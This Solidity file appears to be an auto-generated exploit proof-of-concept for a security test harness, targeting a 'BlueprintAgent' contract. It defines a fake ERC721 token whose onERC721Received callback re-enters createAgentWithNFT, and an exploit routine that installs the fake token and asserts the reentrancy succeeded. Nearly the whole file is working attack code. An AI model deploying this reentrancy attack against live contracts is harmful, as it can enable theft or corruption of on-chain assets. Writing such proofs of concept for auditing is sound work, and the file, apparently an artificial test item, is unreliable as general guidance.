// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";

interface IBlueprintAgent_9112_L00_r3 {
    function createAgentWithNFT(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

contract ReentrantNFT_9112_L00_r3 is IERC721 {
    IBlueprintAgent_9112_L00_r3 public blueprint;
    bytes32 public projectId;
    uint256 public tokenId = 1;
    bool public reentered;

    constructor(address _blueprint) {
        blueprint = IBlueprintAgent_9112_L00_r3(_blueprint);
    }

    function attack(bytes32 _projectId) external {
        projectId = _projectId;
        blueprint.createAgentWithNFT(_projectId, "proposal", address(0), "https://x", tokenId);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!reentered) {
            reentered = true;
            blueprint.createAgentWithNFT(projectId, "proposal", address(0), "https://x", tokenId);
        }
        return this.onERC721Received.selector;
    }

    function ownerOf(uint256) external view override returns (address) { return address(this); }
    function balanceOf(address) external pure override returns (uint256) { return 1; }
    function transferFrom(address, address, uint256) external override {}
    function safeTransferFrom(address, address, uint256) external override {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external override {}
    function approve(address, uint256) external override {}
    function getApproved(uint256) external pure override returns (address) { return address(0); }
    function setApprovalForAll(address, bool) external override {}
    function isApprovedForAll(address, address) external pure override returns (bool) { return false; }
    function supportsInterface(bytes4) external pure override returns (bool) { return true; }
}

contract Exploit_9112_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_9112_L00_r3 nft = new ReentrantNFT_9112_L00_r3(address(blueprint));
        blueprint.setNFTContractAddress(address(nft));

        _attacker(address(nft));

        nft.attack(projectId);

        assertTrue(nft.reentered(), "reentrancy did not occur");
    }
}
